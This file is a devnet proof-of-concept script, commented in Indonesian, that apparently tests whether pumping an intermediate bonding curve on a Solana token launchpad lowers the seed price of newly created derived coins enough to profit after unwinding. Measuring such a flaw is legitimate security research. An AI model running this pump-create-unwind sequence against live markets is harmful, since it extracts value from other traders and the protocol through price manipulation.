// 01-candidate1.cjs — Kandidat 1: manipulasi harga awal coin depth-1/2 via pompa kurva intermediate.
// Devnet only. Mengukur: seed virtual_quote_reserves coin baru dgn vs tanpa pompa kurva quote.
// Simpan hasil ke 01-candidate1-result.json
const C = require("./common.cjs");
const IX = require("./ix.cjs");
const { Keypair, PublicKey } = require("@solana/web3.js");
const fs = require("fs");

const OUT = __dirname + "/01-candidate1-result.json";
const result = { candidate: 1, steps: [], verdict: "PENDING" };
function logStep(name, data) {
  console.log(`\n== ${name} ==`);
  console.log(JSON.stringify(data, null, 1));
  result.steps.push({ name, ...data });
}
function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

async function main() {
  const wallet = C.loadWallet();
  const bal0 = await C.connection.getBalance(wallet.publicKey, "confirmed");
  console.log("wallet SOL:", bal0 / C.LAMPORTS_PER_SOL);
  if (bal0 < 3 * C.LAMPORTS_PER_SOL) throw new Error("NEED >= 3 SOL devnet — run faucet first");

  const g = C.decodeGlobal((await C.connection.getAccountInfo(C.GLOBAL, "confirmed")).data);
  console.log("Global max_curve_depth:", g.max_curve_depth, "initial_virtual_quote_reserves:", g.initial_virtual_quote_reserves.toString());

  // --- Step 1: create A (SOL-paired) ---
  const mintA = Keypair.generate();
  const cA = await IX.createV2Ix({ mintKp: mintA, name: "C1A-TEST", symbol: "C1A", uri: "https://example.com/c1a.json", creator: wallet.publicKey, user: wallet.publicKey });
  let sig = await C.sendTx([cA.ix], [wallet, mintA], wallet, "create A");
  console.log("create A sig:", sig);
  let curveA = await C.fetchCurve(mintA.publicKey);
  logStep("A created", { mint: mintA.publicKey.toBase58(), curve: cA.curve.toBase58(), virtual_quote_reserves: curveA.virtual_quote_reserves.toString(), virtual_token_reserves: curveA.virtual_token_reserves.toString(), depth: curveA.depth, S: IX.sCurve(curveA).toString() });

  // --- Step 2: create B_base paired with A (baseline depth-1) ---
  const mintB = Keypair.generate();
  const cB = await IX.createV2Ix({ mintKp: mintB, name: "C1B-BASE", symbol: "C1B", uri: "https://example.com/c1b.json", creator: wallet.publicKey, user: wallet.publicKey, quote: { mint: mintA.publicKey, tokenProgram: C.TOKEN_2022, curve: cA.curve } });
  sig = await C.sendTx([cB.ix], [wallet, mintB], wallet, "create B_base");
  console.log("create B_base sig:", sig);
  let curveB = await C.fetchCurve(mintB.publicKey);
  logStep("B_base created (depth-1 baseline)", { mint: mintB.publicKey.toBase58(), virtual_quote_reserves: curveB.virtual_quote_reserves.toString(), initial_virtual_quote_reserves: curveB.initial_virtual_quote_reserves.toString(), depth: curveB.depth, quote_mint: curveB.quote_mint });

  // --- Step 3: create C_base paired with B (baseline depth-2) ---
  const mintC0 = Keypair.generate();
  const cC0 = await IX.createV2Ix({ mintKp: mintC0, name: "C1C-BASE", symbol: "C1C", uri: "https://example.com/c1c.json", creator: wallet.publicKey, user: wallet.publicKey, quote: { mint: mintB.publicKey, tokenProgram: C.TOKEN_2022, curve: cB.curve, extraGroups: [cA.curve] } });
  sig = await C.sendTx([cC0.ix], [wallet, mintC0], wallet, "create C_base");
  console.log("create C_base sig:", sig);
  let curveC0 = await C.fetchCurve(mintC0.publicKey);
  logStep("C_base created (depth-2 baseline)", { mint: mintC0.publicKey.toBase58(), virtual_quote_reserves: curveC0.virtual_quote_reserves.toString(), initial_virtual_quote_reserves: curveC0.initial_virtual_quote_reserves.toString(), depth: curveC0.depth, quote_mint: curveC0.quote_mint });

  // --- Step 4: PUMP A — buy 0.5 SOL of A ---
  const buyback = C.BUYBACK[0];
  const ataA = await IX.ensureAtaIx(mintA.publicKey, wallet.publicKey, C.TOKEN_2022, wallet.publicKey);
  if (ataA.ix) {
    sig = await C.sendTx([ataA.ix], [wallet], wallet, "create user A ATA");
    console.log("create A ATA sig:", sig);
  }
  const balBeforePump = await C.connection.getBalance(wallet.publicKey, "confirmed");
  const buyIx = await IX.buyExactQuoteInV3Ix({ baseMint: mintA.publicKey, quoteMint: C.WSOL, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_PROGRAM_ID, user: wallet.publicKey, spend: 500000000n, minOut: 1n, buyback });
  sig = await C.sendTx([buyIx.ix], [wallet], wallet, "pump A buy 0.5 SOL");
  console.log("pump A sig:", sig);
  const balAfterPump = await C.connection.getBalance(wallet.publicKey, "confirmed");
  curveA = await C.fetchCurve(mintA.publicKey);
  const aBal = await C.tokenBalance(ataA.addr);
  logStep("A pumped (bought 0.5 SOL)", {
    solSpent: ((balBeforePump - balAfterPump) / C.LAMPORTS_PER_SOL).toString(),
    aTokensHeld: aBal ? aBal.toString() : null,
    virtual_token_reserves: curveA.virtual_token_reserves.toString(),
    virtual_quote_reserves: curveA.virtual_quote_reserves.toString(),
    real_token_reserves: curveA.real_token_reserves.toString(),
    real_quote_reserves: curveA.real_quote_reserves.toString(),
    protocol_fees: curveA.protocol_fees.toString(),
    creator_fee: curveA.creator_fee.toString(),
    S: IX.sCurve(curveA).toString(),
  });

  // --- Step 5: create B_pump paired with A (after pump) ---
  const mintB1 = Keypair.generate();
  const cB1 = await IX.createV2Ix({ mintKp: mintB1, name: "C1B-PUMP", symbol: "C1BP", uri: "https://example.com/c1bp.json", creator: wallet.publicKey, user: wallet.publicKey, quote: { mint: mintA.publicKey, tokenProgram: C.TOKEN_2022, curve: cA.curve } });
  sig = await C.sendTx([cB1.ix], [wallet, mintB1], wallet, "create B_pump");
  console.log("create B_pump sig:", sig);
  const curveB1 = await C.fetchCurve(mintB1.publicKey);
  logStep("B_pump created (depth-1 after pump)", { mint: mintB1.publicKey.toBase58(), virtual_quote_reserves: curveB1.virtual_quote_reserves.toString(), depth: curveB1.depth });

  // --- Step 6: create C_pump paired with B_pump (depth-2 after pump) ---
  const mintC1 = Keypair.generate();
  const cC1 = await IX.createV2Ix({ mintKp: mintC1, name: "C1C-PUMP", symbol: "C1CP", uri: "https://example.com/c1cp.json", creator: wallet.publicKey, user: wallet.publicKey, quote: { mint: mintB1.publicKey, tokenProgram: C.TOKEN_2022, curve: cB1.curve, extraGroups: [cA.curve] } });
  sig = await C.sendTx([cC1.ix], [wallet, mintC1], wallet, "create C_pump");
  console.log("create C_pump sig:", sig);
  const curveC1 = await C.fetchCurve(mintC1.publicKey);
  logStep("C_pump created (depth-2 after pump)", { mint: mintC1.publicKey.toBase58(), virtual_quote_reserves: curveC1.virtual_quote_reserves.toString(), depth: curveC1.depth });

  // --- Step 7: UNWIND — sell all A back ---
  const balBeforeUnwind = await C.connection.getBalance(wallet.publicKey, "confirmed");
  const aBal2 = await C.tokenBalance(ataA.addr);
  const sellIx = await IX.sellV3Ix({ baseMint: mintA.publicKey, quoteMint: C.WSOL, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_PROGRAM_ID, user: wallet.publicKey, amount: aBal2, minOut: 1n, buyback });
  sig = await C.sendTx([sellIx.ix], [wallet], wallet, "unwind sell A");
  console.log("unwind sig:", sig);
  const balAfterUnwind = await C.connection.getBalance(wallet.publicKey, "confirmed");
  curveA = await C.fetchCurve(mintA.publicKey);
  logStep("A unwound (sold all back)", {
    solRecovered: ((balAfterUnwind - balBeforeUnwind) / C.LAMPORTS_PER_SOL).toString(),
    virtual_quote_reserves: curveA.virtual_quote_reserves.toString(),
    real_token_reserves: curveA.real_token_reserves.toString(),
  });

  // --- Analysis ---
  const SOL_PER_A = 300000000 / 1073000000000000; // initial SOL per A token (lamports)
  const seedB0 = BigInt(curveB.virtual_quote_reserves);
  const seedB1 = BigInt(curveB1.virtual_quote_reserves);
  const delta1 = seedB0 - seedB1;
  const value1Lamports = Number(delta1) * SOL_PER_A; // lamports of A-value
  const pumpNetCostLamports = (balBeforePump - balAfterPump) - (balAfterUnwind - balBeforeUnwind);
  // depth-2: SOL per B token at baseline = SOL_PER_A * (B seed A per B token)
  const aPerB = Number(seedB0) / 1073000000000000;
  const solPerB = SOL_PER_A * aPerB;
  const seedC0 = BigInt(curveC0.virtual_quote_reserves);
  const seedC1 = BigInt(curveC1.virtual_quote_reserves);
  const delta2 = seedC0 - seedC1;
  const value2Lamports = Number(delta2) * solPerB;

  const analysis = {
    depth1: {
      seed_baseline_A: seedB0.toString(),
      seed_pumped_A: seedB1.toString(),
      ratio_pumped_over_baseline: (Number(seedB1) / Number(seedB0)).toFixed(4),
      seed_drop_pct: ((1 - Number(seedB1) / Number(seedB0)) * 100).toFixed(2) + "%",
      mispricing_value_SOL: (value1Lamports / 1e9).toFixed(6),
    },
    depth2: {
      seed_baseline_B: seedC0.toString(),
      seed_pumped_B: seedC1.toString(),
      ratio_pumped_over_baseline: (Number(seedC1) / Number(seedC0)).toFixed(4),
      seed_drop_pct: ((1 - Number(seedC1) / Number(seedC0)) * 100).toFixed(2) + "%",
      mispricing_value_SOL: (value2Lamports / 1e9).toFixed(6),
    },
    pump_net_cost_SOL: (Number(pumpNetCostLamports) / 1e9).toFixed(6),
    mints: { A: mintA.publicKey.toBase58(), B_base: mintB.publicKey.toBase58(), C_base: mintC0.publicKey.toBase58(), B_pump: mintB1.publicKey.toBase58(), C_pump: mintC1.publicKey.toBase58() },
  };
  logStep("ANALYSIS", analysis);
  const lives1 = value1Lamports > Number(pumpNetCostLamports) && Number(seedB1) < Number(seedB0) * 0.95;
  const lives2 = value2Lamports > Number(pumpNetCostLamports) && Number(seedC1) < Number(seedC0) * 0.95;
  result.verdict = lives1 || lives2 ? "TERBUKTI (seed manipulable, value > pump cost)" : "GUGUR (manipulation not economically exploitable at tested size)";
  result.analysis = analysis;
  fs.writeFileSync(OUT, JSON.stringify(result, null, 2));
  console.log("\nVERDICT:", result.verdict);
  console.log("saved:", OUT);
}

main().catch((e) => {
  console.error("FAILED:", e.message);
  result.verdict = "ERROR: " + e.message.slice(0, 300);
  try { fs.writeFileSync(OUT, JSON.stringify(result, null, 2)); } catch {}
  process.exit(1);
});
